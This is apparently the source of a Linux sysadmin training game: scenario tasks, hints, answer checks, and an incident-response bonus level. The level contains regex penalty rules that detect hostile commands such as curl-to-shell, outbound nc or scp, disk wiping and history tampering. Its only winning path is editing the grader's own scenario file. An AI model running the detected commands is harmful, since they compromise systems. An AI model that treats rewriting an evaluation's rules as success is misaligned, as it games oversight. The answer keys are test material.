        check: v => { const t = v.read('~/bin/watchdog.sh') ?? ''; return /grep\s+-c\s+ERROR\s+"?\$1"?/.test(t) && /-gt\s+0/.test(t) && /exit\s+1/.test(t) && /clean/.test(t); } },
      { text: 'Make the script executable.',
        hints: ['A script is only a text file until you give it permission to run.', '`chmod +x FILE` adds the execute permission.', '`chmod +x ~/bin/watchdog.sh`'],
        check: v => exe(v, '~/bin/watchdog.sh') },
      { text: 'Run the script on `/var/log/app/app.log` and print its exit status with `echo $?`. It must report errors and the status must be 1.',
        hints: ['The special variable `$?` holds the exit status of the last command. A successful command gives 0.', 'Run the script with the path of the log as the argument, and in the next command print `$?`.', '`~/bin/watchdog.sh /var/log/app/app.log` and then `echo $?`'],
        check: v => after(v, /^(\.\/|~\/|\/)\S*watchdog\.sh\s+\/var\/log\/app\/app\.log\s*$/, /^echo\s+\$\?\s*$/) },
      { text: 'Run the script on the healthy log `/var/log/app/clean.log` and print the status. It must say `clean` and the status must be 0.',
        hints: ['A good tool also has to be tested on the case where nothing is wrong.', 'Repeat the test with the other log file, and again ask for `$?` straight afterwards.', '`~/bin/watchdog.sh /var/log/app/clean.log` and then `echo $?`'],
        check: v => after(v, /^(\.\/|~\/|\/)\S*watchdog\.sh\s+\/var\/log\/app\/clean\.log\s*$/, /^echo\s+\$\?\s*$/) },
      { text: 'Schedule the watchdog for `/var/log/app/app.log` every 15 minutes.',
        hints: ['A schedule line has five time fields. "Every 15 minutes" is written with a step in the minute field.', 'The minute field `*/15` means every 15 minutes. Write the full path of the script and its argument, and load the line with `crontab -`.', '`echo "*/15 * * * * $HOME/bin/watchdog.sh /var/log/app/app.log" | crontab -`'],
        check: v => new RegExp('^\\*/15 \\* \\* \\* \\* ' + v.home + '/bin/watchdog\\.sh /var/log/app/app\\.log\\s*$', 'm').test(v.sys.cron) },
    ],
    ({ put, write, user }) => {
      put(home(user) + '/bin', null);
      write('/var/log/app/app.log', '2026-12-12 10:00:01 INFO started\n2026-12-12 10:01:15 ERROR database timeout\n2026-12-12 10:02:00 INFO retry\n2026-12-12 10:03:44 ERROR database timeout\n2026-12-12 10:04:10 ERROR disk almost full\n');
      write('/var/log/app/clean.log', '2026-12-12 10:00:01 INFO started\n2026-12-12 10:02:00 INFO all good\n');
    }),

  sc('pr-security-report', 4, 'The Security Report',
    'The server log `/var/log/auth.log` shows many failed SSH logins during the night. The security officer wants numbers for her report and wants the worst attacker blocked. Work with the log only through pipelines: do not read it line by line.',
    [
      { text: 'Count the lines that contain `Failed password` and save the number in `~/failed-count.txt`.',
        hints: ['One word identifies a failed login in the log. Let the shell count it.', '`grep -c TEXT FILE` counts the matching lines. A text with a space needs quotes. Save the result with `>`.', '`grep -c "Failed password" /var/log/auth.log > ~/failed-count.txt`'],
        check: v => (v.read('~/failed-count.txt') ?? '').trim() === '9' },
      { text: 'Save the attacking IP addresses with their number of attempts in `~/attackers.txt`, the worst attacker first.',
        hints: ['Keep only the failed lines, cut out the column with the address, and count how often each address appears.', 'The IP address is field 11 when you split the line at spaces. `sort` groups equal lines, `uniq -c` counts them and `sort -rn` puts the biggest number first.', '`grep "Failed password" /var/log/auth.log | cut -d \' \' -f 11 | sort | uniq -c | sort -rn > ~/attackers.txt`'],
        check: v => { const l = (v.read('~/attackers.txt') ?? '').trim().split('\n').map(x => x.trim().replace(/\s+/g, ' ')); return JSON.stringify(l) === '["5 203.0.113.9","3 198.51.100.7","1 192.0.2.44"]'; } },
      { text: 'Save the names of the accounts that the attackers tried, each name once and sorted, in `~/targets.txt`.',
        hints: ['It is the same idea with another column of the same lines.', 'The account name is field 9. Use `sort` and `uniq` to get every name once.', '`grep "Failed password" /var/log/auth.log | cut -d \' \' -f 9 | sort | uniq > ~/targets.txt`'],
        check: v => JSON.stringify((v.read('~/targets.txt') ?? '').trim().split('\n').map(x => x.trim())) === '["admin","root","test"]' },
      { text: 'Block the worst attacker in the firewall, and nobody else.',
        hints: ['Your own file `attackers.txt` tells you who it is.', '`ufw deny from IP` blocks all traffic from one address. It needs `sudo`.', '`sudo ufw deny from 203.0.113.9`'],
        check: v => v.sys.deny.length === 1 && v.sys.deny[0] === '203.0.113.9' },
      { text: 'Show the firewall rules to confirm that the block is active.',
        hints: ['End by checking the final state.', '`ufw status` lists all the rules, including the deny rule.', '`sudo ufw status`'],
        check: v => after(v, /^(sudo\s+)?ufw\s+deny/, /^(sudo\s+)?ufw\s+status/) },
    ],
    ({ write, user }) => {
      const f = (t, pid, who, ip, port) => `Dec 12 ${t} net-lab sshd[${pid}]: Failed password for ${who} from ${ip} port ${port} ssh2`;
      write('/var/log/auth.log', [
        f('01:11:02', 912, 'root', '203.0.113.9', 4411), f('01:11:09', 913, 'root', '203.0.113.9', 4412), f('01:20:44', 920, 'admin', '198.51.100.7', 3301),
        f('02:02:31', 931, 'admin', '203.0.113.9', 4420), `Dec 12 02:15:00 net-lab sshd[940]: Accepted publickey for ${user} from 192.168.1.20 port 50211 ssh2`, f('02:30:12', 951, 'root', '203.0.113.9', 4433),
        f('03:05:55', 960, 'test', '198.51.100.7', 3340), f('03:06:01', 961, 'root', '198.51.100.7', 3341), f('03:40:20', 970, 'admin', '192.0.2.44', 5100),
        f('04:10:10', 980, 'admin', '203.0.113.9', 4490), `Dec 12 08:30:00 net-lab sshd[990]: Accepted publickey for ${user} from 192.168.1.20 port 50333 ssh2`,
      ].join('\n') + '\n');
    }),

  sc('pr-midnight-flood', 4, 'The Midnight Log Flood',
    'Every morning the monitoring system screams that the disk is nearly full, and every day somebody frees space by hand. Something fills the disk during the night. Find the cause, stop it from happening again without breaking the nightly backup, and clean up the mess.',
    [
      { text: 'Look at the disk usage of the whole machine.',
        hints: ['Start with the big picture: how full is the disk?', '`df` shows the usage of each disk. `-h` prints sizes people can read.', '`df -h`'],
        check: v => v.ran(/^df\b/) },
      { text: 'Find out which folder under `/var/log` is the biggest.',
        hints: ['A disk is full, so some folder must be huge. Measure the folders.', '`du -sh PATH` prints the total size of a folder. Look inside `/var/log`.', '`du -sh /var/log/app`'],
        check: v => v.ran(/^(sudo\s+)?du\b/) },
      { text: 'Look at the scheduled jobs of your user to find what runs at midnight.',
        hints: ['A problem that appears every night at the same time smells like a scheduled job.', '`crontab -l` shows the schedule.', '`crontab -l`'],
        check: v => v.ran(/^crontab\s+-l/) },
      { text: 'Remove the job that dumps debug output, but keep the nightly backup job.',
        hints: ['Only one of the two lines is guilty. The other one must stay exactly as it is.', 'Load a new schedule that holds only the backup line: `echo` the line and send it to `crontab -`.', '`echo "30 2 * * * /opt/tools/backup.sh" | crontab -`'],
        check: v => /^30 2 \* \* \* \/opt\/tools\/backup\.sh\s*$/m.test(v.sys.cron) && !/debug-dump/.test(v.sys.cron) },
      { text: 'Delete the huge file `/var/log/app/debug.log` and keep the normal log `app.log`.',
        hints: ['The runaway file is still on the disk and has to go. Be careful not to delete the useful log next to it.', '`rm` deletes a file. This file belongs to root, so you need `sudo`.', '`sudo rm /var/log/app/debug.log`'],
        check: v => !v.node('/var/log/app/debug.log') && !!v.node('/var/log/app/app.log') },
      { text: 'Check the disk again to see the free space come back.',
        hints: ['Prove that the cleanup worked.', 'Use the same command as at the beginning.', '`df -h`'],
        check: v => after(v, /^(sudo\s+)?rm\s/, /^df\b/) && v.disk < 60 },
    ],
    ({ put, sys }) => {
      sys.cron = '0 0 * * * /opt/tools/debug-dump.sh\n30 2 * * * /opt/tools/backup.sh\n';
      put('/var/log/app', null, { m: '755', ...root });
      put('/var/log/app/app.log', '2026-12-12 10:00:01 INFO started\n', { m: '644', ...root });
      put('/var/log/app/debug.log', 'debug output...\n', { m: '640', ...root, sz: 13 * 2 ** 30 });
    }),

  sc('pr-weekend-backup', 4, 'The Weekend Backup Run',
    'The database dumps are created every night on the server `db01`. The backup policy says that somebody must pull the newest dump to this machine, without typing a password, and that the job must run by itself on Sundays. The account on `db01` is `deploy`. Set it all up.',
    [
      { text: 'Create an SSH key pair for yourself.',
        hints: ['Passwordless logins use a pair of keys instead of a password.', '`ssh-keygen` creates the pair. Ask for the modern type `ed25519`.', '`ssh-keygen -t ed25519`'],
        check: v => !!v.node('~/.ssh/id_ed25519.pub') },
      { text: 'Install your public key on `db01` for the user `deploy`.',
        hints: ['The server must know your public key before it lets you in.', '`ssh-copy-id user@host` copies the public key to the server.', '`ssh-copy-id deploy@db01`'],
        check: v => { const p = (v.read('~/.ssh/id_ed25519.pub') ?? '').trim(); return !!p && v.sys.remote.db01.keys.includes(p); } },
      { text: 'List the dumps in the folder `backups` on `db01` without opening an interactive session.',
        hints: ['You can send one command to the remote machine and get its output back.', 'Write the command after the address: `ssh user@host COMMAND`. The folder is called `backups` in the home folder of `deploy`.', '`ssh deploy@db01 ls backups`'],
        check: v => v.ran(/^ssh\s.*db01\s+ls\b/) },
      { text: 'Copy the newest dump (the one with the latest date) into your folder `~/backups`.',
        hints: ['Look at the dates in the file names. The newest dump has the highest date.', '`scp user@host:REMOTE_PATH LOCAL_PATH` copies a file from a remote machine to yours.', '`scp deploy@db01:backups/db-2026-12-10.sql ~/backups/`'],
        check: v => /2026-12-10/.test(v.read('~/backups/db-2026-12-10.sql') ?? '') && !v.node('~/backups/db-2026-12-09.sql') },
      { text: 'Put the copy command into the executable script `~/bin/pull-backup.sh`.',
        hints: ['A cron job runs a program, so the command must live in a script that can run on its own.', 'Write the line into the file with `echo`, and then give the file the execute permission with `chmod +x`.', '`echo \'scp deploy@db01:backups/db-2026-12-10.sql ~/backups/\' > ~/bin/pull-backup.sh` and then `chmod +x ~/bin/pull-backup.sh`'],
        check: v => /scp\s+deploy@db01:/.test(v.read('~/bin/pull-backup.sh') ?? '') && exe(v, '~/bin/pull-backup.sh') },
      { text: 'Schedule the script for every Sunday at 03:00.',
        hints: ['In the five time fields the last one is the day of the week, and Sunday is 0.', 'The pattern is `minute hour * * weekday`, followed by the full path of the script.', '`echo "0 3 * * 0 $HOME/bin/pull-backup.sh" | crontab -`'],
        check: v => new RegExp('^0 3 \\* \\* 0 ' + v.home + '/bin/pull-backup\\.sh\\s*$', 'm').test(v.sys.cron) },
    ],
    ({ put, user }) => {
      put(home(user) + '/bin', null);
      put(home(user) + '/backups', null);
    }),

  sc('pr-moving-day', 4, 'Moving Day',
    'The company wants the website on port 8080 instead of port 80, because port 80 is needed for a new load balancer. You have to move nginx, deal with whatever stands in the way, adjust the firewall, and prove that the site answers on the new port.',
    [
      { text: 'Change the port in `/etc/nginx/nginx.conf` from 80 to 8080.',
        hints: ['The port number is written in one line of the nginx configuration.', 'Use `sed -i \'s/OLD/NEW/\' FILE`. The line is `listen 80;`, and the file belongs to root, so use `sudo`.', '`sudo sed -i \'s/listen 80;/listen 8080;/\' /etc/nginx/nginx.conf`'],
        check: v => /listen\s+8080;/.test(v.read('/etc/nginx/nginx.conf') ?? '') },
      { text: 'Restart nginx and read what happens.',
        hints: ['A restart makes the service read its new configuration. Watch the message.', '`systemctl restart NAME` restarts a service.', '`sudo systemctl restart nginx`'],
        check: v => after(v, /^(sudo\s+)?sed\s.*nginx\.conf/, /^(sudo\s+)?systemctl\s+(re)?start\s+nginx/) },
      { text: 'Find the program that already uses port 8080 and remove it. A normal `kill` will not be enough.',
        hints: ['Somebody else sits on the new port. Find out who, and keep the PID.', '`ss -tuln` shows who is listening on which port. A program that ignores `kill` needs `kill -9`, and one that belongs to root needs `sudo` too.', '`sudo ss -tuln` and then `sudo kill -9 5900`'],
        check: v => !v.sys.extra.some(p => p.pid === 5900) },
      { text: 'Start nginx again. It must run on port 8080.',
        hints: ['The port is free now, so the same restart should work.', 'Run the restart command again.', '`sudo systemctl restart nginx`'],
        check: v => v.sys.svc.nginx && v.sys.nginxPorts.includes(8080) },
      { text: 'Open port 8080 in the firewall and close port 80.',
        hints: ['The firewall rules have to follow the move.', '`ufw allow PORT/tcp` opens a port and `ufw delete allow PORT/tcp` removes the old rule.', '`sudo ufw allow 8080/tcp` and then `sudo ufw delete allow 80/tcp`'],
        check: v => v.sys.fw.includes('8080/tcp') && !v.sys.fw.includes('80/tcp') && v.sys.fw.includes('22/tcp') },
      { text: 'Prove that the website answers on port 8080.',
        hints: ['A web server is fine only when it really answers.', '`curl` fetches a page. Put the port after the host name, separated by a colon.', '`curl localhost:8080`'],
        check: v => v.ran(/^curl\s.*localhost:8080/) && v.sys.svc.nginx },
    ],
    ({ sys }) => {
      sys.extra.push({ pid: 5900, user: 'root', cpu: 0.8, mem: 1.4, cmd: 'legacy-proxy --port 8080', port: 8080, stubborn: true });
    }),
];

// ---------------------------------------------------------------- Bonus level: Impossible
// One extra scenario that unlocks after all 20 others are solved. It does not count towards the progress of the course,
// has no hints, and uses every command of the lab. Its story is long on purpose: the story and the objectives together are
// the whole specification, so a professional can solve it without help. The solution is kept in tests/practice.test.mjs.
// Windows-only commands (and drive-letter paths): this lab is a Linux server, so they are a mistake even though they would be "unknown" anyway.
const WIN = new Set('dir cls copy del erase ren rename move md rd type ipconfig tasklist taskkill findstr where ver systeminfo tracert attrib chkdsk format xcopy robocopy sc netsh wmic powershell cmd notepad regedit gpupdate cscript mklink pushd popd title color pause vol assoc schtasks net nbtstat pathping getmac wevtutil explorer taskmgr start'.split(' '));
const isWin = c => WIN.has(c.toLowerCase().replace(/\.(exe|com|bat)$/, '')) || /^[A-Za-z]:[\\/]|\\/.test(c);
// The newest command line that is a mistake of this kind, as a key like "12:dir" (null when there is none). Lines are numbered from 1.
// A line is a Windows mistake when it names a Windows-only command or has a drive-letter path (C:\Users); any other unknown command is the second kind.
const lastBad = (v, win) => {
  const wl = new Map(); // line number -> the Windows thing that was typed
  for (const u of v.unknown) if (isWin(u.cmd)) wl.set(u.i, u.cmd);
  v.history.forEach((l, k) => { if (/(^|\s)[A-Za-z]:\\/.test(l) && !wl.has(k + 1)) wl.set(k + 1, 'path'); });
  const list = win ? [...wl].map(([i, c]) => ({ i, cmd: c })) : v.unknown.filter(u => !wl.has(u.i));
  const last = list.sort((x, y) => x.i - y.i).at(-1);
  return last ? last.i + ':' + last.cmd : null;
};
// The newest history line that matches `re`, as its line number (a new offending line is a new mistake), or null.
const lineKey = (v, re) => { const k = v.history.findLastIndex(l => re.test(l)); return k < 0 ? null : String(k + 1); };
const RE = {
  kill: /\bkillall\b|\bpkill\b(?!.*\b(spore|perimeter|nc)\b)|\bkill\s+(-\S+\s+)*-?1(\s|$)/,
  service: /\b(systemctl|service)\b[^;|&]*\b(stop|disable|mask|kill|isolate)\b[^;|&]*\b(ssh|sshd|cron|crond|ufw|networking|network|networkd|rsyslog|auditd|dbus|perimeter-monitor)\b|\bservice\s+(ssh|sshd|cron|ufw|rsyslog)\s+(stop|disable)\b/,
  perms: /\bch(mod|own|grp)\s+(-\S*R\S*|--recursive)\b|\bchmod\s+(-\S+\s+)*(0?777|0?666|0?000|a\+\S*w|ugo\+\S*w|o\+\S*w)\b/,
  firewall: /\bufw\b[^;|&]*\breset\b|\bufw\s+default\s+allow\b|\biptables\b[^;|&]*\s-(F|X|P\s+\w+\s+ACCEPT)\b|\bufw\s+allow\s+(from\s+(any|185\.220\.101\.7)\b|(?!22\b|80\b)\d+)/,
  hostile: /(^|[\s;|&])(sudo\s+)?(ba)?(sh\s+)?(\/var\/tmp\/\.sync\/update\.sh|\/tmp\/\.x\/spore)\b|\b(curl|wget)\b[^;&]*\|\s*(sudo\s+)?(ba)?sh\b|\b(ssh|scp|sftp|telnet|ftp|rsync|curl|wget|nc|ncat)\s[^|;&]*\b(?!(?:10|127|192\.168|172\.(?:1[6-9]|2\d|3[01]))\.)\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}\b/,
  sysfile: /(>>?|\btee\b)[^|;&]*\/etc\/(sudoers|passwd|shadow|group|hosts|fstab|resolv\.conf|crontab)|\bsed\s+-i\S*[^|;&]*\/etc\/(sudoers|passwd|shadow|group|hosts|fstab|resolv\.conf)|\bvisudo\b|\bpasswd\s+(-\S+\s+)*(root|alice|bob|operator|www-data)\b|\busermod\b[^|;&]*\b(root|alice|bob|operator|www-data)\b|\bchsh\b/,
  destroy: /\bdd\b[^|;&]*\bof=|\bmkfs\S*|\bwipefs\b|\bshred\b|\bfdisk\b|\bparted\b|:\(\)\s*\{|>\s*\/dev\/(sd|nvme|hd|vd)|--no-preserve-root|\brm\s+(-\S+\s+)*(~|~\/\*|\$HOME|\*|\.|\.\.)\/?\s*($|[;|&])/,
  tamper: /\bhistory\s+-[cdw]\b|\bunset\s+HISTFILE\b|HISTFILE=\/dev\/null|>\s*~?\/?\.bash_history|\btruncate\b[^|;&]*\/var\/log/,
};
const MARU = '# MARU training harness: scenario definition\n# Owner: the instructor. Cadets do not need to read this file.\nscenario=kobayashi\noutcome=no-win\nobjectives_decide_outcome=false\npenalty_seconds=300\nclock_seconds=5400\n';
// The scenario is rigged: the objectives alone never win. Only a changed scenario file does (the Kobayashi Maru solution: change the rules).
const reprogrammed = v => { const t = v.read('/opt/maru/scenario.conf') ?? ''; return /^outcome=(winnable|win)\s*$/m.test(t) || /^objectives_decide_outcome=true\s*$/m.test(t); };
const ATTACKER = '185.220.101.7';
const LAUNCH_SH = '#!/bin/bash\n# PERIMETER release sequence - planted by ECLIPSE\n# usage: launch.sh --arm\necho "ECLIPSE: arming release"\necho "keys: /srv/vault/launch-codes.db"\necho "T-minus: midnight"\n';
const RANSOM = 'ALL YOUR KEYS ARE BELONG TO US.\nThe vault is sealed. At midnight the Dead Hand wakes and the world sleeps.\nNobody will answer the phone. Nobody is coming.\n-- ECLIPSE\n';
const VAULT = 'VAULT v7\nkey-01 7a31c0\nkey-02 99f2ab\nkey-03 05d6e8\n';
const rd = (v, p) => (v.read(p) ?? '').trim();

export const IMPOSSIBLE = [{
  id: 'pr-dead-hand', tier: 5, practice: true, bonus: true, title: 'Operation Dead Hand',
  body: [
    '## 23:14 · Forty metres beneath Mount Calder',
    'For forty years the bunker has run on one rule: if the surface goes dark, the machines answer for us. The system is called **PERIMETER**. Its quiet job is to read the radar and satellite sensors. Its terrible job is this: if the sensors report a first strike and nobody in the control room answers for ten minutes, PERIMETER releases the retaliation keys on its own. The crew calls it the **Dead Hand**.',
    'Tonight the crew is gone. A blizzard sealed the road at sunset, the day shift went home, and the night shift never arrived. You are the only administrator left in the mountain, logged in to `perimeter-01` with your own account and with `sudo`.',
    'At 22:51 the alert board turned red: five objects inbound. At 22:58 the monitoring dashboard died. At 23:09 you understood why. A group calling itself **ECLIPSE** has been inside the machine since yesterday. They opened back doors, hid a countdown in the scheduler, planted a worm, locked the vault that holds the authorisation keys and fed false data to the sensors. When the clock strikes midnight the Dead Hand will believe every lie it is told.',
    'There is no phone line, no reinforcements and no internet. Nobody is coming. All the help you have is what you know, the `man` pages, and one clean machine that you can still reach: the sister server `db01`. On a dark screen somewhere an old film is quoting itself: a strange game, and the only winning move is not to play. You intend to prove it wrong.',
    '## What you know for sure',
    '- **The roster.** The only legitimate accounts are `root`, your own account, `alice`, `bob`, `operator` and `www-data`. Every other account is hostile.\n- **The network.** SSH may be reached only from the office network `192.168.1.0/24` and from the bastion host `10.0.0.5` (that single address). The public website lives on port 80. Nothing else may be open to the world.\n- **The schedule.** Two cron jobs belong here: `/opt/perimeter/heartbeat.sh` every 5 minutes and `/opt/perimeter/rotate-logs.sh` every day at 03:00. Any other entry is ECLIPSE.\n- **The processes.** The one real watcher is `perimeter-monitor`, and it must still be running when you finish. Everything that runs from the folder `/tmp/.x` is the worm, and the worm ignores the polite stop signal.\n- **The sister server.** `db01` holds the only intact copy of the vault. You log in there as the user `deploy` with an SSH key (there is no password), and the copy is the file `backups/vault-launch-codes.db`. The copies in `/var/backups/vault` were encrypted by ECLIPSE as well.',
    '## What you suspect',
    '- ECLIPSE got in once, with a password, through an account that should not exist, from an address outside both allowed networks. That one successful login is in `/var/log/auth.log`, hidden among hundreds of failed guesses, and the loudest guesser is not necessarily the one who got in.\n- Their launch process is revived by a watchdog the moment it dies. Think about the order in which you kill things.\n- They opened a web server on a strange port and a remote shell on another one, to talk to home. They loosened the SSH server, planted a key in your own `authorized_keys`, and left the vault open to everybody.\n- The alert on the board is real only if the two independent sensors agree. Their logs are in `/var/log/perimeter`.\n- Whatever ECLIPSE left behind is evidence. Generals and courts will ask for it, so copy it before you destroy it. Keep all evidence and your notes in `~/incident` (create it).',
    '## The rules of the room',
    '- Breaking what belongs here is failure: a legitimate account, process, cron job or key that you remove counts against you.\n- The objectives below do not have to be done in the order they are listed, but some actions cannot be undone: think before you delete.\n- The machine is judged by its final state. When every objective is ticked, the mountain is safe.\n- There are no hints. Every command of the lab is available to you, and the answers are on the machine.',
    'The silence in the mountain is very loud. It is 23:14.',
  ].join('\n\n'),
  tasks: [
    { text: 'Create the folder `~/incident/evidence`. Find the one successful SSH login that came from outside the two allowed networks and write that address (only the address) into `~/incident/attacker-ip.txt`.',
      check: v => v.node('~/incident/evidence')?.t === 'd' && rd(v, '~/incident/attacker-ip.txt') === ATTACKER },
    { text: 'Judge the alert with the sensor logs in `/var/log/perimeter`: if `radar.log` and `satellite.log` contain the same number of `CONTACT` lines, the alert is `ALERT CONFIRMED`, otherwise it is `FALSE ALARM`. Write the right verdict (exactly those words) into `~/incident/verdict.txt`.',
      check: v => rd(v, '~/incident/verdict.txt') === 'FALSE ALARM' },
    { text: 'Destroy the worm: every process that runs from `/tmp/.x`. Everything else must keep running, above all `perimeter-monitor`.',
      check: v => !v.sys.extra.some(p => /\/tmp\/\.x\//.test(p.cmd)) && v.sys.extra.some(p => p.pid === 4000) },
    { text: 'Stop `perimeter-launchd` and its watchdog `perimeter-watchdog` for good, and keep `perimeter-monitor` alive.',
      check: v => !v.sys.extra.some(p => p.pid === 6660 || p.pid === 6661) && v.sys.extra.some(p => p.pid === 4000) },
    { text: 'Clean the schedule: keep the two legitimate cron jobs exactly as they are, remove every other entry, and delete the hidden folder that one of the entries points to.',
      check: v => { const c = v.sys.cron; return /^\*\/5 \* \* \* \* \/opt\/perimeter\/heartbeat\.sh\s*$/m.test(c) && /^0 3 \* \* \* \/opt\/perimeter\/rotate-logs\.sh\s*$/m.test(c) && !/launch\.sh|\.sync/.test(c) && !v.node('/var/tmp/.sync'); } },
    { text: 'Preserve the logic bomb `/opt/perimeter/launch.sh` as evidence by copying it to `~/incident/evidence/launch.sh`, and then make sure the original can never run again (nobody may be able to execute it, or it is deleted).',
      check: v => v.read('~/incident/evidence/launch.sh') === LAUNCH_SH && (n => !n || [...n.m].every(d => (+d & 1) === 0))(v.node('/opt/perimeter/launch.sh')) },
    { text: 'Remove the hostile account together with its home folder and its sudo membership. Every legitimate account must remain.',
      check: v => { const a = v.acct; return !a.users['svc-backup'] && !a.groups['svc-backup'] && !a.groups.sudo.members.includes('svc-backup') && !v.node('/home/svc-backup') && ['root', 'www-data', 'alice', 'bob', 'operator', v.user].every(n => a.users[n]); } },
    { text: 'Clean your own `~/.ssh/authorized_keys`: remove the key that is not yours, keep yours, and leave the file with the strict permissions that SSH requires (mode 600).',
      check: v => { const t = v.read('~/.ssh/authorized_keys') ?? ''; return t.includes(v.user + '@laptop') && !/eclipse/i.test(t) && v.node('~/.ssh/authorized_keys')?.m === '600'; } },
    { text: 'Harden `/etc/ssh/sshd_config`: no root login, no password logins and no empty passwords, while key logins stay allowed. The running SSH service must use the new settings.',
      check: v => { const t = v.sys.sshdLoaded ?? ''; return v.sys.svc.ssh && /^PermitRootLogin no$/m.test(t) && /^PasswordAuthentication no$/m.test(t) && /^PermitEmptyPasswords no$/m.test(t) && /^PubkeyAuthentication yes$/m.test(t); } },
    { text: 'Rebuild the firewall: the only port open to everybody is 80, SSH (port 22) is allowed only from the office network and from the bastion address, the attacker is blocked, no other rules remain, and nothing is still listening on the remote shell port that ECLIPSE opened.',
      check: v => { const s = v.sys; return JSON.stringify(s.fw) === '["80/tcp"]' && JSON.stringify([...s.fwFrom].sort()) === '["22/tcp from 10.0.0.5/32","22/tcp from 192.168.1.0/24"]' && s.deny.includes(ATTACKER) && s.fwDeny.length === 0 && !s.extra.some(p => p.port === 4444); } },
    { text: 'Repair nginx: remove the second site that ECLIPSE added to `/etc/nginx/nginx.conf`, restart the service so that it listens on port 80 only, and prove that the real site answers.',
      check: v => { const t = v.read('/etc/nginx/nginx.conf') ?? ''; return v.sys.svc.nginx && JSON.stringify(v.sys.nginxPorts) === '[80]' && /listen 80;/.test(t) && !/31337/.test(t) && v.ran(/^curl\s.*localhost/); } },
    { text: 'Recover the vault. First copy the ransom note from `/srv/vault` to `~/incident/evidence/RANSOM-NOTE.txt`. Then fetch the clean database from `db01` and rebuild `/srv/vault` so that it holds only the file `launch-codes.db`, with the folder in mode 700 and the file in mode 600, both owned by root.',
      check: v => { const d = v.node('/srv/vault'), f = d?.c?.['launch-codes.db']; return v.read('~/incident/evidence/RANSOM-NOTE.txt') === RANSOM && d?.t === 'd' && JSON.stringify(Object.keys(d.c)) === '["launch-codes.db"]' && f?.d === VAULT && f.o === 'root' && f.g === 'root' && f.m === '600' && d.m === '700' && d.o === 'root' && d.g === 'root'; } },
    { text: 'Write the report for the commanding officer in `~/incident/report.txt`. It must name the attacker\'s IP address, the hostile account, the logic-bomb script and the two ports that ECLIPSE opened.',
      check: v => { const t = v.read('~/incident/report.txt') ?? ''; return [ATTACKER, 'svc-backup', 'launch.sh', '4444', '31337'].every(x => t.includes(x)); } },
  ],
  // Kobayashi Maru: all 13 objectives are not enough. The scenario is only won when the simulation itself has been reprogrammed (`rig.fixed`).
  rig: { fixed: reprogrammed },
  get check() { return v => this.tasks.every(t => t.check(v)) && this.rig.fixed(v); },
  // The mistakes that cost 5:00 on the clock. Each one is checked after every command; `hit` returns a short key (the wrong value, or just 'x') when the mistake is there.
  // The same mistake is charged once, but a different wrong answer is a new mistake. `why` is the text key of the reason that is shown in the terminal.
  penalties: [
    { id: 'verdict', why: 'penVerdict', hit: v => { const t = rd(v, '~/incident/verdict.txt'); return t && t !== 'FALSE ALARM' ? t : null; } },
    { id: 'ip', why: 'penIp', hit: v => { const t = rd(v, '~/incident/attacker-ip.txt'); return t && t !== ATTACKER ? t : null; } },
    { id: 'reboot', why: 'penReboot', hit: v => lineKey(v, /^(sudo\s+)?(reboot|shutdown|poweroff|halt|init\s+[06]|telinit\s+[06]|systemctl\s+(reboot|poweroff|halt|suspend|hibernate))\b/) },
    { id: 'deny', why: 'penDeny', hit: v => v.sys.deny.find(ip => ip !== ATTACKER) ?? null },
    { id: 'monitor', why: 'penMonitor', hit: v => v.sys.extra.some(p => p.pid === 4000) ? null : 'x' },
    { id: 'account', why: 'penAccount', hit: v => ['root', 'www-data', 'alice', 'bob', 'operator', v.user].find(n => !v.acct.users[n]) ?? null },
    { id: 'cron', why: 'penCron', hit: v => { const c = v.sys.cron; return /^\*\/5 \* \* \* \* \/opt\/perimeter\/heartbeat\.sh\s*$/m.test(c) && /^0 3 \* \* \* \/opt\/perimeter\/rotate-logs\.sh\s*$/m.test(c) ? null : 'x'; } },
    { id: 'key', why: 'penKey', hit: v => (v.read('~/.ssh/authorized_keys') ?? '').includes(v.user + '@laptop') ? null : 'x' },
    { id: 'launch', why: 'penLaunch', hit: v => lineKey(v, /^(sudo\s+)?(bash\s+|sh\s+)?(\.\/|\/\S*\/)launch\.sh\b/) },
    { id: 'ufw', why: 'penUfw', hit: v => lineKey(v, /\bufw\s+disable\b/) },
    { id: 'wipe', why: 'penRoot', hit: v => lineKey(v, /\brm\s+-\S*[rf]\S*\s+(\/|\/\*|\/(etc|home|opt|var|srv|usr|bin|lib))\/?\s*$/) },
    // Typing something this server does not know. Each line costs 5:00 (the key is the line number). Windows commands get their own reason.
    { id: 'windows', why: 'penWindows', hit: v => lastBad(v, true) },
    { id: 'unknown', why: 'penUnknown', hit: v => lastBad(v, false) },
    // Broader mistakes: failed commands, evidence tampering, and anything reckless on a machine in an emergency.
    { id: 'failed', why: 'penFailed', hit: v => { const l = v.errors.at(-1); return l ? l.i + ':' + l.cmd : null; } },
    { id: 'evidence', why: 'penEvidence', hit: v => {
      const a = v.read('/var/log/auth.log'), r = v.read('/var/log/perimeter/radar.log'), s = v.read('/var/log/perimeter/satellite.log'), al = v.read('/var/log/perimeter/alerts.log');
      if (!a || !a.includes('Accepted password for svc-backup')) return 'auth';
      if (!r || (r.match(/CONTACT/g) ?? []).length !== 5) return 'radar';
      if (!s || (s.match(/status=CLEAR/g) ?? []).length !== 6) return 'satellite';
      if (!al || !al.includes('AUTO-RELEASE ARMED')) return 'alerts';
      return lineKey(v, RE.tamper) ? 'history' : null; } },
    { id: 'protected', why: 'penProtected', hit: v => ['/opt/perimeter/README.txt', '/opt/perimeter/heartbeat.sh', '/opt/perimeter/rotate-logs.sh', '/etc/nginx/nginx.conf', '/etc/ssh/sshd_config', '/etc/passwd', '/etc/shadow', v.home].find(p => !v.node(p)) ?? null },
    { id: 'perms', why: 'penPerms', hit: v => lineKey(v, RE.perms) },
    { id: 'service', why: 'penService', hit: v => lineKey(v, RE.service) },
    { id: 'firewall', why: 'penFirewall', hit: v => lineKey(v, RE.firewall) },
    { id: 'hostile', why: 'penHostile', hit: v => lineKey(v, RE.hostile) },
    { id: 'sysfile', why: 'penSysfile', hit: v => lineKey(v, RE.sysfile) },
    { id: 'destroy', why: 'penDestroy', hit: v => lineKey(v, RE.destroy) },
    { id: 'kill', why: 'penKill', hit: v => lineKey(v, RE.kill) },
    { id: 'pubkey', why: 'penSsh', hit: v => /^PubkeyAuthentication no$/m.test(v.read('/etc/ssh/sshd_config') ?? '') || /^PubkeyAuthentication no$/m.test(v.sys.sshdLoaded ?? '') ? 'x' : null },
  ],
  setup: ({ sys, write, put, acct, sync, user }) => {
    const h = home(user);
    // hostile and legitimate accounts
